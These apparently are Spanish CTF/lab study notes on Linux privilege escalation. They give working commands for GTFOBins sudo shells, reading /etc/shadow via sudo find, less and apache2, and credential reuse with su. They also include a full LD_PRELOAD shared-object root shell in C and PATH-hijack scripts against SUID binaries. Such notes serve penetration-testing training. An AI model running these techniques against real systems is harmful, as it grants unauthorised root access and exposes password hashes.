# Sudo y su — binarios permitidos y credenciales reutilizadas

`sudo -l`, GTFOBins, contraseñas reutilizadas con `su` e hijack del PATH.

## 1. Punto de partida: enumeración

```
sudo -l
```

`sudo -l` es lo primero: lista qué binarios puedes ejecutar sin contraseña.

## 2. GTFOBins (abuso de binarios con sudo/SUID)

Buscar el binario en [https://gtfobins.github.io](https://gtfobins.github.io) y copiar el comando. Ejemplos usados en el repo:

**node:**

```
sudo node -e 'require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})'
```

**crash (SUID):**

```
sudo /usr/bin/crash -h
```

**most (lectura de archivos como root):**

```
sudo -u root /usr/bin/most /root/root.txt
```

Dentro de `most` se lanza un shell con `!` y se sale con `q`.

**find (sudo):**

```
sudo /usr/bin/find . -exec /bin/sh -p \;
```

- Ejemplo real (**Promoción de Operaciones**): `sudo -l` → `(root) NOPASSWD: /usr/bin/find` → shell root → `cat /root/flag.txt`.
- `id` tras entrar muestra `uid=1001 ... euid=0(root)` — el privilegio es el **efectivo**.

## 5. Credenciales reutilizadas (`su`)

Las contraseñas encontradas en ficheros de configuración o vaults suelen reutilizarse en otras cuentas del mismo sistema:

```
su <usuario>
# contraseña encontrada en la configuración
cat user.txt
```

Ejemplos del repo:

- **Domino**: la contraseña de `config.php` (`D3v0ps!2024`) servía también para el usuario `devops`.
- **Monitor silencioso**: password de `secret.config` → SSH como `sysadmin`; password del vault KeePass → `su root`.

> Ojo: el usuario de un servicio web (`www-data`) normalmente **no** puede usar `su`; en ese caso reconéctate por SSH con esas credenciales.

## 5b. Leer archivos como root (find / less / nano / apache2)

Con `find` bajo sudo, `-exec cat` lee cualquier archivo (flag, shadow...):

```
sudo find /home/ubuntu -name flag2.txt -exec cat {} \;
sudo find /etc -maxdepth 1 -name shadow -exec grep -E "^usuario1|^usuario2" {} \;
```

También sirven `sudo less /etc/shadow` (ver y salir con `q`) o `sudo nano /etc/shadow`.

Truco **apache2** (si está en sudo): su opción `-f` carga un config alternativo y filtra la **1ª línea** del archivo en el mensaje de error:

```
sudo apache2 -f /etc/shadow
# [error] ... línea 1: root:$6$...
```

## 5c. LD_PRELOAD con sudo (`env_keep`)

Si `sudo -l` muestra `env_keep+=LD_PRELOAD`, inyectar una `.so` que lanza shell root:

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0); setuid(0);
    system("/bin/bash");
}
```

```
gcc -fPIC -shared -o shell.so shell.c -nostartfiles
sudo LD_PRELOAD=/home/user/ldpreload/shell.so find
```

→ shell root: la `.so` se carga antes que el programa sudo (solo si real==efectivo).

## 6. Hijack del PATH

Si un script de `sudo` ejecuta un binario sin ruta absoluta (`find`, `ls`...), creamos uno falso en un directorio que controlamos:

```
echo "/bin/bash" > find
chmod 777 find
echo $PATH
```

Y ejecutamos el script forzando el PATH:

```
sudo PATH=/ruta/controlada:$PATH /ruta/controlada/script.sh
```

### 6a. Con binario SUID (sin `sudo`)

Si hay un binario **SUID** que llama a `system("algo")` sin ruta absoluta, basta con
meter nuestra carpeta **primera** en el `PATH` y crear el binario ahí:

```bash
# 1. Localizar el SUID no estándar y la carpeta escribible
find / -perm -4000 -type f 2>/dev/null
find / -writable -type d 2>/dev/null | grep -v -E "^/(proc|sys|dev)"

# 2. Crear el binario falso en la carpeta escribible
cp /bin/bash /ruta/escritura/THM && chmod +x /ruta/escritura/THM

# 3. Meter la carpeta la PRIMERA en el PATH y ejecutar el SUID
export PATH=/ruta/escritura:$PATH
/usr/local/bin/suid_binario
```

- El SUID **no resetea el `PATH`**: hereda el del usuario → corre **nuestro** binario como root.
- Si el binario no acepta argumentos, usar un script en vez de bash:

```bash
printf '#!/bin/sh\ncp /root/flag.txt /tmp/f.out\nchmod 644 /tmp/f.out\n' > /ruta/escritura/THM
chmod +x /ruta/escritura/THM
export PATH=/ruta/escritura:$PATH
/usr/local/bin/suid_binario
cat /tmp/f.out
```

- `/tmp` casi nunca está en el `PATH` → añadirla con `export PATH=/tmp:$PATH`.
- Ejemplo real (**TryHackMe PATH**): `/home/murdoch/test` (SUID root) ejecutaba `thm`
  sin ruta; `/home/murdoch` era `777` → flag `THM-736628929`.
- **Limpieza:** si `/tmp` tiene sticky bit y el archivo lo creó root, borrarlo
  reutilizando el propio exploit.
